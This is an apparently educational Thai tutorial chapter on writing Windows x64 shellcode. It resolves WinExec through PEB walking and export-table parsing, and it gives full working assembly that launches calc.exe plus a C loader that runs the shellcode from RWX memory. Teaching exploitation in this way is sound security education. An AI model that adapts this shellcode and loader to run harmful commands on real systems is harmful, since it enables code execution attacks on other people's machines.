---
title: Shellcoding
order: 20
draft: false
description: เขียน shellcode บน Windows ในวันที่ syscall ตรง ๆ ไม่ได้
cover: /images/pwnbook/windows/stack-based/shellcoding/cover.png
downloads:
  - name: win-shellcode.zip
    url: /downloads/pwnbook/windows/win-shellcode.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
date: 2026-12-23
---

# บทนำ

ถ้าพูดถึง `shellcode` บน Linux หลาย ๆ คนก็น่าจะนึกถึงโค้ดสั้น ๆ ประมาณนี้ใช่ไหมครับ

```asm showLineNumbers=false
; execve("/bin/sh", 0, 0)
mov rax, 59
lea rdi, [rel binsh]
xor esi, esi
xor edx, edx
syscall
```

ยัดเลข `syscall` ใส่ `rax` ใส่ argument แล้วก็ `syscall` จบ ไม่กี่ bytes ก็ได้ shell แล้ว

แต่พอย้ายมา Windows ชีวิตมันไม่ได้ง่ายแบบนั้นแล้วครับ 555

> [!IMPORTANT] ปัญหา 2 ข้อของ shellcode บน Windows
> 1. **เรียก `syscall` ตรง ๆ ไม่ได้** เพราะเลข syscall เปลี่ยนไปเรื่อย ๆ ตาม version ของ Windows เราเลยต้องเรียกผ่าน function ใน `DLL` เช่น `WinExec` ใน `kernel32.dll`
> 2. **แต่เราไม่รู้ address ของ `WinExec`** เพราะ `ASLR` สุ่ม Base ของ `kernel32.dll` ใหม่ทุกครั้งที่ Boot

เพราะฉะนั้นแล้ว shellcode ของเราจะต้อง **"หา address เองให้ได้ตอนรัน"** ครับ ซึ่งนี่แหละคือเนื้อหาของบทนี้

> [!NOTE]
> บทนี้จะมี Assembly เยอะหน่อยนะครับ แต่ไม่ต้องกลัว ผมจะพาไล่ไปทีละขั้นเลย ^^ \
> เป้าหมายของเราคือ shellcode ที่เรียก `WinExec("calc.exe", 1)` ครับ

----
# แผนการ

สิ่งที่ shellcode ของเราต้องทำมี 3 ขั้นตอนครับ

1. หา `Base Address` ของ `kernel32.dll`
2. หา address ของ `WinExec` ที่อยู่ในนั้น
3. เรียก `WinExec("calc.exe", 1)`

> "แล้วจะไปหา Base ของ `kernel32.dll` จากไหน ในเมื่อมันสุ่ม ?"

Windows เก็บคำตอบไว้ให้เราแล้วครับ ใน struct ที่ชื่อว่า **`PEB`**

# ขั้นที่ 1: หา kernel32.dll ผ่าน PEB

ทุก Process บน Windows จะมี struct ชื่อ `PEB` (Process Environment Block) ที่เก็บข้อมูลของ Process ตัวเองไว้ และ หนึ่งในนั้นก็คือ **รายชื่อ `DLL` ทั้งหมดที่ถูกโหลด** พร้อม `Base Address` ครับ

ส่วนวิธีไปหา `PEB` ก็ง่ายมาก เพราะ register `gs` จะชี้ไปที่ `TEB` (Thread Environment Block) เสมอ และ ใน `TEB` ก็มี pointer ไปหา `PEB` อยู่

แค่ทฤษฎีเฉย ๆ อาจจะไม่เห็นภาพ เรามาไล่ดูใน `WinDbg` กันดีกว่าครับ

![peb](/images/pwnbook/windows/stack-based/shellcoding/peb-walk.png "ไล่จาก `TEB` ไปจนถึงรายชื่อ module ทั้งหมด")

- [1] `gs:[0x60]` คือ `TEB->ProcessEnvironmentBlock` หรือก็คือ address ของ `PEB`
- [2] `PEB+0x18` คือ `Ldr` ชี้ไปหา `PEB_LDR_DATA`
- [3] `Ldr+0x20` คือ `InMemoryOrderModuleList` เป็น `Linked List` ของ module ทั้งหมด
- [4] แต่ละ node ใน list คือ `LDR_DATA_TABLE_ENTRY` ที่มี `DllBase` (`+0x30`) เก็บ Base Address ของ module นั้นไว้

และ คำสั่งสุดท้ายในรูปก็คือการไล่ตาม `Linked List` นี้ไปเรื่อย ๆ ครับ

ตัวแรกคือตัวโปรแกรมเอง ตัวที่สองคือ `ntdll.dll` และ ตัวที่สามคือ **`KERNEL32.DLL`** ครับ!

บน Windows สมัยนี้ลำดับจะเป็นแบบนี้ครับ เพราะมันเรียงตามลำดับที่ถูกโหลดเข้ามา เพราะฉะนั้นแล้วเราแค่เดินไป 2 ก้าวก็ถึง `kernel32.dll` แล้ว

```asm showLineNumbers=false
mov  rax, [gs:0x60]     ; PEB
mov  rax, [rax+0x18]    ; PEB->Ldr
mov  r11, [rax+0x20]    ; ตัวแรก  = .exe
mov  r11, [r11]         ; ตัวที่สอง = ntdll.dll
mov  r11, [r11]         ; ตัวที่สาม = kernel32.dll
mov  r9,  [r11+0x20]    ; DllBase
```

> [!WARNING] ทำไม `DllBase` ถึงเป็น `+0x20` ไม่ใช่ `+0x30` ?
> เพราะ pointer ใน list มันไม่ได้ชี้ไปที่ "หัว" ของ `LDR_DATA_TABLE_ENTRY` ครับ แต่ชี้ไปที่ field `InMemoryOrderLinks` ที่อยู่ `+0x10` \
> เพราะฉะนั้นแล้ว `DllBase` ที่อยู่ `+0x30` จากหัว ก็จะอยู่ห่างจาก pointer ของเราแค่ `0x30 - 0x10 = 0x20` (ใน `WinDbg` ข้างบนผมถึงต้อง `-10` ไงครับ)

# ขั้นที่ 2: หา WinExec ใน Export Table

ได้ Base ของ `kernel32.dll` มาแล้ว ทีนี้เราก็ต้องหาว่า `WinExec` อยู่ตรงไหนของมัน

จำ `IAT` ที่เก็บว่าโปรแกรม **import** อะไรเข้ามาบ้างได้ไหมครับ ฝั่ง `DLL` เองก็มีตารางที่บอกว่ามัน **export** อะไรออกไปบ้างเหมือนกัน เรียกว่า `Export Directory`

```stack title="จาก Base ของ kernel32.dll ไปหา Export Directory"
base+0x3c | e_lfanew | offset ไปหา NT Headers
NT+0x88 | Export Directory RVA
```

```stack title="Export Directory"
+0x18 | NumberOfNames | จำนวนชื่อทั้งหมด
+0x1c | AddressOfFunctions | array ของ address (RVA)
+0x20 | AddressOfNames | array ของชื่อ function (RVA)
+0x24 | AddressOfNameOrdinals | array ที่เชื่อม "ชื่อ" กับ "address"
```

> [!TIP]
> `RVA` (Relative Virtual Address) ก็คือ `offset` จาก Base ของ module นั่นแหละครับ เวลาจะใช้ก็ต้องเอาไปบวกกับ Base ก่อนเสมอ

ขั้นตอนการหาก็จะเป็นแบบนี้ครับ

1. วนดูชื่อใน `AddressOfNames` ทีละตัวจนกว่าจะเจอ `"WinExec"` สมมติว่าเจอที่ตัวที่ `i`
2. เอา `i` ไปเปิดใน `AddressOfNameOrdinals[i]` จะได้เลข `ordinal`
3. เอา `ordinal` ไปเปิดใน `AddressOfFunctions[ordinal]` จะได้ `RVA` ของ `WinExec`
4. บวกกับ Base ก็จะได้ address จริง

> โครตซับซ้อนเลยวุ้ย 😭

ใช่ครับ 555 แต่มันก็คือสิ่งเดียวกับที่ `GetProcAddress()` ทำอยู่ข้างหลังนั่นแหละ

ส่วนการเทียบชื่อ ผมมีทริคอยู่นิดนึงครับ คำว่า `"WinExec"` รวม null byte ตอนท้ายแล้วมันยาว **8 bytes พอดี** เพราะฉะนั้นแล้วเราเทียบด้วย register 64-bit ตัวเดียวได้เลย ไม่ต้องวนเทียบทีละตัวอักษร

```asm showLineNumbers=false
mov  r10, 0x00636578456e6957    ; "WinExec\0" (little endian)
```

# ขั้นที่ 3: ประกอบร่าง

เอาทั้งหมดมารวมกันก็จะได้ shellcode หน้าตาแบบนี้ครับ

```asm title="shellcode.asm"
; shellcode.asm - WinExec("calc.exe", 1)
bits 64

start:
    sub  rsp, 0x28                  ; Shadow Space + Stack Alignment

    ; [1] หา Base Address ของ kernel32.dll ผ่าน PEB
    mov  rax, [gs:0x60]             ; TEB->ProcessEnvironmentBlock (PEB)
    mov  rax, [rax+0x18]            ; PEB->Ldr
    mov  r11, [rax+0x20]            ; Ldr->InMemoryOrderModuleList  (ตัวแรก = .exe)
    mov  r11, [r11]                 ; ตัวที่สอง = ntdll.dll
    mov  r11, [r11]                 ; ตัวที่สาม = kernel32.dll
    mov  r9,  [r11+0x20]            ; DllBase

    ; [2] หา Export Directory ของ kernel32.dll
    mov  eax, [r9+0x3c]             ; e_lfanew (offset ไปหา NT Headers)
    mov  eax, [r9+rax+0x88]         ; RVA ของ Export Directory
    lea  rdx, [r9+rax]
    mov  ecx, [rdx+0x18]            ; NumberOfNames
    mov  r8d, [rdx+0x20]            ; AddressOfNames
    add  r8,  r9

    ; [3] วนหาชื่อ "WinExec"
    mov  r10, 0x00636578456e6957    ; "WinExec\0"
find:
    dec  rcx
    mov  eax, [r8+rcx*4]            ; RVA ของชื่อ function ตัวที่ rcx
    cmp  [r9+rax], r10
    jne  find

    ; [4] เอา index ไปหา address จริงของ WinExec
    mov  r8d, [rdx+0x24]            ; AddressOfNameOrdinals
    add  r8,  r9
    movzx ecx, word [r8+rcx*2]
    mov  r8d, [rdx+0x1c]            ; AddressOfFunctions
    add  r8,  r9
    mov  eax, [r8+rcx*4]
    add  rax, r9                    ; rax = WinExec

    ; [5] WinExec("calc.exe", 1)
    lea  rcx, [rel cmd]
    mov  edx, 1
    call rax

    add  rsp, 0x28
    ret

cmd: db "calc.exe", 0
```

```bash
$ nasm -f bin shellcode.asm -o shellcode.bin
$ wc -c shellcode.bin
134 shellcode.bin
```

134 bytes ครับ ถ้าเทียบกับ `execve` บน Linux ที่ใช้แค่ 20 กว่า bytes ก็ถือว่าเยอะกว่ากันหลายเท่าเลย

> [!NOTE] อย่าลืม Calling Convention ของ Windows
> - บรรทัดแรก `sub rsp, 0x28` คือการจอง `Shadow Space` (0x20) ให้ `WinExec` และ จัด `Stack Alignment` ไปในตัว ถ้าลืมบรรทัดนี้ `WinExec` จะไปเขียนทับ Stack ของคนอื่น หรือ พังเพราะ Stack ไม่ align ครับ
> - argument ใส่ใน `rcx` กับ `rdx` ไม่ใช่ `rdi` กับ `rsi`
> - ผมเลือกใช้แค่ `rax`, `rcx`, `rdx`, `r8` - `r11` เพราะเป็น register ที่ Windows อนุญาตให้ function ทำพังได้ (`volatile`) shellcode ของเราเลย `ret` กลับไปหาคนเรียกได้อย่างปลอดภัย

# ลองรันดู

เราจะทดสอบ shellcode ยังไงดี ? วิธีที่ง่ายที่สุดคือเขียนโปรแกรมเล็ก ๆ มารันมันตรง ๆ เลยครับ

```c {10,13}
// runner.c
#include <stdio.h>
#include <string.h>
#include <windows.h>

unsigned char shellcode[] = { 0x48, 0x83, 0xec, 0x28, /* ... shellcode.bin ... */ };

int main() {
    void *mem = VirtualAlloc(NULL, sizeof(shellcode), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    memcpy(mem, shellcode, sizeof(shellcode));
    printf("shellcode @ %p (%zu bytes)\n", mem, sizeof(shellcode));
    ((void (*)())mem)();
    puts("back in main!");
    return 0;
}
```

`VirtualAlloc` ก็คือ `mmap` ของฝั่ง Windows ครับ เราขอ memory ก้อนใหม่ที่เป็น `PAGE_EXECUTE_READWRITE` (`RWX`) มา copy shellcode ลงไป แล้วก็เรียกมันเหมือนเป็น function ตัวนึง

![calc](/images/pwnbook/windows/stack-based/shellcoding/sc-calc.png "shellcode ของเราเด้ง calc แล้ว `ret` กลับมาที่ `main` ได้ด้วย")

`calc.exe` เด้งขึ้นมา และ `back in main!` ก็บอกเราว่า shellcode `ret` กลับมาได้อย่างปลอดภัยครับ ^^

# แล้วเอาไปวางบน Stack ได้ไหม ?

ถ้าเป็นบท [ret2stack](/pwnbook/userland/stack-based/ret2stack/) ของฝั่ง Linux เราจะเอา shellcode ไปวางไว้บน Stack แล้วกระโดดไปรันใช่ไหมครับ เพราะฉะนั้นผมเลยลองแก้ `runner.c` ให้ copy shellcode ลงไปในตัวแปรบน Stack แทน แถมยัง compile ด้วย `/NXCOMPAT:NO` เพื่อปิด `DEP` ด้วย

```c
    unsigned char mem[sizeof(shellcode)];       // อยู่บน Stack
    memcpy(mem, shellcode, sizeof(shellcode));
```

![stackexec](/images/pwnbook/windows/stack-based/shellcoding/sc-stackexec.png "`cl stackexec.c /link /NXCOMPAT:NO`")

พังครับ 😭 `-1073741819` หรือ `0xC0000005` (`Access Violation`) ทั้ง ๆ ที่เราสั่งปิด `DEP` ไปแล้วแท้ ๆ

> [!CAUTION]
> บน Windows 64-bit ตัว `DEP` จะ **เปิดอยู่เสมอ** สำหรับ Process ที่เป็น 64-bit ครับ flag `/NXCOMPAT:NO` ไม่มีผลอะไรเลย \
> หมายความว่าเทคนิค `ret2shellcode` แบบตรง ๆ ที่เราทำกันบน Linux ใช้ไม่ได้บน Windows x64 ต่อให้โจทย์ใจดีแค่ไหนก็ตาม

> "อ้าว แล้วจะเขียน shellcode ไปทำไม ?"

เพราะว่ามันยังมีทางอยู่ครับ ถ้าเราทำให้ memory ที่ shellcode อยู่ **กลายเป็นรันได้** ซะก่อน เช่น ไปเรียก `VirtualProtect` หรือ `VirtualAlloc` แบบที่ `runner.c` ทำ

แต่ในเมื่อเรายังรันโค้ดของตัวเองไม่ได้ แล้วจะไปเรียก function พวกนั้นได้ยังไง ? คำตอบก็คือ `ROP` ครับ ซึ่งเราจะไปคุยกันในบทถัดไป

> [!TIP] เรื่องที่ยังไม่ได้พูดถึง
> ถ้าลองเปิด `shellcode.bin` ดูจะเห็นว่ามี `0x00` อยู่เต็มไปหมดเลยครับ ซึ่งถ้าช่องโหว่ของเราเกิดจาก `strcpy` ที่หยุด copy เมื่อเจอ null byte shellcode ตัวนี้ก็จะถูกตัดขาดกลางทาง \
> byte ที่ใช้ไม่ได้แบบนี้เรียกว่า `Bad Characters` และ การเขียน shellcode ให้หลบมันได้ก็เป็นอีกศาสตร์นึงเลยครับ

ไฟล์ทั้งหมดอยู่ใน `win-shellcode.zip` ด้านบนนะครับ

ประมาณนี้ครับ! เจอกันในบท `ROP` ครับ ^^
